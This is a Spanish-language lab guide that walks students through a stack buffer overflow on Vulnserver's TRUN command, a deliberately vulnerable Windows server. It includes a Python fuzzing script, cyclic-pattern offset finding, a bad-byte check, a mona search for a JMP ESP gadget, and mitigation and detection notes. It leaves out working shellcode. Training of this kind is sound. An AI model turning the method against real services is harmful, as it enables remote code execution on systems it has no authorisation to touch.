# Lab 2 — Vulnserver: desbordamiento por red en Windows

**Nivel:** avanzado · **Duración:** 6 h · **Plataforma:** Windows (VM) · **Mitigaciones:** sin DEP, sin ASLR

> **Estado de verificación.** Documentado, **no ejecutado** aquí: requiere una VM de Windows y el binario de Vulnserver. Cada paso indica la salida esperada para que puedas comprobarlo en tu laboratorio. Mientras no lo ejecutes, es un procedimiento.

Vulnserver es un servidor TCP pequeño, escrito a propósito con fallos, que se usa en formación de exploit development. Su comando `TRUN` copia el argumento en un buffer fijo sin comprobar la longitud. Es el equivalente Windows de lo que hiciste con `stack.c`, pero por red y con un objetivo realista.

## Qué vas a practicar

- Fuzzear un protocolo de texto con un cliente propio.
- Calcular el offset exacto hasta `EIP` con un patrón cíclico.
- Identificar bytes que rompen el payload.
- Encontrar un salto a `ESP` y medir el espacio para shellcode.
- Documentar el exploit y su defensa.

## 1. Preparación

En la VM de Windows (sin red puente, snapshot tomado):

```text
vulnserver.exe
```

**Qué deberías ver.**

```text
Starting vulnserver version 1.00
Listening on port 9999
```

Se comprueba desde la VM de análisis (Kali o similar) en la misma red interna:

```bash
nc -nv 192.168.56.20 9999
```

```text
Welcome to Vulnerable Server! Enter HELP for help.
```

`HELP` lista comandos: `TRUN`, `GTER`, `HTER`, `LTER`, `KSTET`, `GDOG`. El que interesa es `TRUN`.

## 2. Fuzzing

El objetivo es encontrar la longitud que rompe el servicio. Se prueba con incrementos y se observa si el proceso muere:

```python
# fuzz.py (en la VM de análisis)
import socket

objetivo = ("192.168.56.20", 9999)
for n in range(100, 5000, 100):
    s = socket.create_connection(objetivo, timeout=2)
    s.recv(1024)
    s.send(b"TRUN /.:" + b"A" * n + b"\r\n")
    try:
        s.recv(1024)
    except Exception:
        print("sin respuesta con", n)
    s.close()
```

**Qué deberías ver.** El servicio responde hasta cierta longitud y deja de hacerlo; en el visor de eventos o en el depurador, una excepción de acceso. El número exacto depende del binario y se anota como punto de partida, no como offset.

## 3. Offset exacto

Un patrón cíclico permite leer en `EIP` cuatro bytes que identifican la posición:

```bash
msf-pattern_create -l 3000
```

Se envía el patrón en lugar de las `A`, se toma el valor de `EIP` en el crash y se busca:

```bash
msf-pattern_offset -q 386F4337
```

**Qué deberías ver.**

```text
[*] Exact match at offset 2003
```

El número es el offset hasta `EIP`. A partir de ahí, la estructura del exploit es siempre la misma: relleno, dirección de salto, `NOP`s y payload.

## 4. Bytes problemáticos

No todos los bytes sobreviven al paso por el protocolo o por funciones de cadena. Se envían todos y se comparan en memoria:

```python
malos = b"\x00\x0a\x0d"
todos = bytes(range(1, 256))
```

**Qué deberías ver.** En el volcado de pila, la secuencia se corta en el primer byte conflictivo. `\x00` suele truncar; `\x0a` y `\x0d` rompen el protocolo de línea. Los que faltan se excluyen del shellcode o se codifican.

## 5. Salto y espacio

Con `EIP` controlado, hay que saltar al buffer. Si `ESP` apunta al inicio del relleno en el momento del crash, un `JMP ESP` sirve. Se busca en los módulos cargados:

```text
!mona jmp -r esp -m "essfunc.dll"
```

**Qué deberías ver.**

```text
0x625011af : jmp esp |  {PUSH ESP} ...
```

La dirección debe no contener bytes problemáticos y pertenecer a un módulo sin ASLR ni SafeSEH. Después se mide el espacio disponible tras el salto con `msf-pattern_offset` y un patrón largo: si hay 300 bytes, el shellcode debe caber y no puede contener los bytes excluidos.

## 6. Exploit y mitigaciones

La estructura es la del taller T0, trasladada a red: relleno de `offset` bytes, dirección de `JMP ESP` en little-endian, `NOP`s y shellcode. La diferencia es que el payload viaja por un socket y el proceso es un servicio.

**No se incluye shellcode funcional**: la página describe la técnica y el lector la implementa en su VM con `msfvenom` o escribiendo el suyo. Un exploit de red copiable sin contexto no aporta nada al curso y sí riesgos.

Defensas que se practican después:

- **DEP**: si el módulo tuviera DEP activo, `JMP ESP` no ejecutaría; habría que usar ROP.
- **ASLR**: si `essfunc.dll` se reubicara, la dirección fija dejaría de servir.
- **SafeSEH/SEHOP**: afectan a los exploits por excepción, no a este.
- **Detección**: un IDS que vea `TRUN /.:` con miles de bytes está viendo el ataque; la regla se escribe en el taller T1.

## 7. Informe

Versión del binario, hash, captura del crash con `EIP` y `ESP`, offset calculado, dirección del salto con su módulo, bytes excluidos y una tabla de mitigaciones con lo que habría cambiado en cada escenario.

## Para profundizar

- Módulo 02 para marcos y convenciones; taller T0 para el desbordamiento local.
- Taller T1 para la regla de detección del ataque.
- Documentación de `mona.py` y de `msf-pattern_create`.

## Referencias verificadas

- **Phil Keeble, «Fuzzing and Exploiting Windows Buffer Overflows — Vulnserver [TRUN]»** — recorrido completo con fuzzing, offset, `JMP ESP` y shellcode: https://philkeeble.com/exploitation/windows/Vulnserver-Walkthrough-Part-2/
- **dunderhay, «Exploiting vulnserver: trun»** — variante con `mona.py` y notas de mitigaciones: https://dunderhay.github.io/posts/vulnserver/trun/
- **Scritty, «Writeup: Vulnserver Remote Code Execution via TRUN()»** — segunda opinión sobre el offset y el salto: https://scritty.medium.com/writeup-vulnserver-remote-code-execution-via-trun-function-df81f087160c
- **thebluetoob/ctf-notes-public** — notas de laboratorio con los pasos de `JMP ESP`: https://github.com/thebluetoob/ctf-notes-public/blob/master/bufferoverflow/vulnserver-trun/7-find-jmp-esp.md

Los tres primeros coinciden en la estructura (offset, salto a `ESP`, espacio para shellcode); el offset exacto y la dirección del salto deben comprobarse en el binario concreto, porque cambian con la versión.
